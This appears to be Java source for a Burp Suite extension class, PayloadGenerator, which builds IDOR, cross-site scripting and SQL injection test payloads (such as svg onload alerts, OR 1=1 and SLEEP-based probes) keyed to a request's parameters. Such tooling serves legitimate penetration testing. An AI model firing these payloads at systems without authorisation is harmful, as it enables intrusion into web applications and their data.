package burp;

import java.net.URLDecoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

public final class PayloadGenerator {
    private static final Pattern NUM_PATTERN = Pattern.compile("\\b(\\d{1,9})\\b");

    private PayloadGenerator() {
    }

    public static String idorPayloads(GroupEntry entry) {
        String key = firstKey(entry);
        Integer base = extractNumericValue(entry, key);
        List<String> values = new ArrayList<>();
        if (base != null) {
            values.add(String.valueOf(base + 1));
            values.add(String.valueOf(base - 1));
        }
        values.add("0");
        values.add("1");
        values.add("-1");
        values.add("[]");

        return joinWithKey(key, values);
    }

    public static String xssPayloads(GroupEntry entry) {
        List<String> payloads = new ArrayList<>();
        payloads.add("\"><svg/onload=alert(1)>");
        payloads.add("<img src=x onerror=alert(1)>");
        payloads.add("\"><script>alert(1)</script>");
        payloads.add("'><svg/onload=alert(1)>");
        payloads.add("<svg/onload=confirm(1)>");
        payloads.add("javascript:alert(1)");
        return joinWithKey(firstKey(entry), payloads);
    }

    public static String sqliPayloads(GroupEntry entry) {
        List<String> payloads = new ArrayList<>();
        payloads.add("' OR 1=1 --");
        payloads.add("\" OR 1=1 --");
        payloads.add("' OR '1'='1' --");
        payloads.add("') OR ('1'='1' --");
        payloads.add("' UNION SELECT NULL --");
        payloads.add("' AND SLEEP(5) --");
        return joinWithKey(firstKey(entry), payloads);
    }

    public static String idorPayloads(String exampleUrl, List<String> keys) {
        String key = firstKey(keys);
        Integer base = extractNumericValue(exampleUrl, key);
        List<String> values = new ArrayList<>();
        if (base != null) {
            values.add(String.valueOf(base + 1));
            values.add(String.valueOf(base - 1));
        }
        values.add("0");
        values.add("1");
        values.add("-1");
        values.add("[]");
        return joinWithKey(key, values);
    }

    public static String xssPayloads(List<String> keys) {
        List<String> payloads = new ArrayList<>();
        payloads.add("\"><svg/onload=alert(1)>");
        payloads.add("<img src=x onerror=alert(1)>");
        payloads.add("\"><script>alert(1)</script>");
        payloads.add("'><svg/onload=alert(1)>");
        payloads.add("<svg/onload=confirm(1)>");
        payloads.add("javascript:alert(1)");
        return joinWithKey(firstKey(keys), payloads);
    }

    public static String sqliPayloads(List<String> keys) {
        List<String> payloads = new ArrayList<>();
        payloads.add("' OR 1=1 --");
        payloads.add("\" OR 1=1 --");
        payloads.add("' OR '1'='1' --");
        payloads.add("') OR ('1'='1' --");
        payloads.add("' UNION SELECT NULL --");
        payloads.add("' AND SLEEP(5) --");
        return joinWithKey(firstKey(keys), payloads);
    }

    private static String firstKey(GroupEntry entry) {
        if (entry == null || entry.getParamKeysSorted().isEmpty()) {
            return "id";
        }
        return entry.getParamKeysSorted().get(0);
    }

    private static String firstKey(List<String> keys) {
        if (keys == null || keys.isEmpty()) {
            return "id";
        }
        return keys.get(0);
    }

    private static String joinWithKey(String key, List<String> values) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < values.size(); i++) {
            String value = values.get(i);
            if (i > 0) {
                sb.append('\n');
            }
            if (value.equals("[]")) {
                sb.append(key).append("[]=").append("1");
            } else {
                sb.append(key).append('=').append(value);
            }
        }
        return sb.toString();
    }

    private static Integer extractNumericValue(GroupEntry entry, String key) {
        if (entry == null) {
            return null;
        }
        String url = entry.getExampleUrl();
        if (url == null) {
            return null;
        }
        int queryIdx = url.indexOf('?');
        if (queryIdx < 0) {
            return null;
        }
        String query = url.substring(queryIdx + 1);
        String[] pairs = query.split("&");
        for (String pair : pairs) {
            int idx = pair.indexOf('=');
            if (idx < 0) {
                continue;
            }
            String k = decode(pair.substring(0, idx));
            if (!k.equals(key)) {
                continue;
            }
            String v = decode(pair.substring(idx + 1));
            Matcher matcher = NUM_PATTERN.matcher(v);
            if (matcher.find()) {
                try {
                    return Integer.parseInt(matcher.group(1));
                } catch (NumberFormatException ignored) {
                    return null;
                }
            }
        }
        return null;
    }

    private static Integer extractNumericValue(String url, String key) {
        if (url == null || key == null || key.isEmpty()) {
            return null;
        }
        int queryIdx = url.indexOf('?');
        if (queryIdx < 0) {
            return null;
        }
        String query = url.substring(queryIdx + 1);
        String[] pairs = query.split("&");
        for (String pair : pairs) {
            int idx = pair.indexOf('=');
            if (idx < 0) {
                continue;
            }
            String k = decode(pair.substring(0, idx));
            if (!k.equals(key)) {
                continue;
            }
            String v = decode(pair.substring(idx + 1));
            Matcher matcher = NUM_PATTERN.matcher(v);
            if (matcher.find()) {
                try {
                    return Integer.parseInt(matcher.group(1));
                } catch (NumberFormatException ignored) {
                    return null;
                }
            }
        }
        return null;
    }

    private static String decode(String value) {
        try {
            return URLDecoder.decode(value, StandardCharsets.UTF_8.name());
        } catch (Exception ex) {
            return value;
        }
    }
}
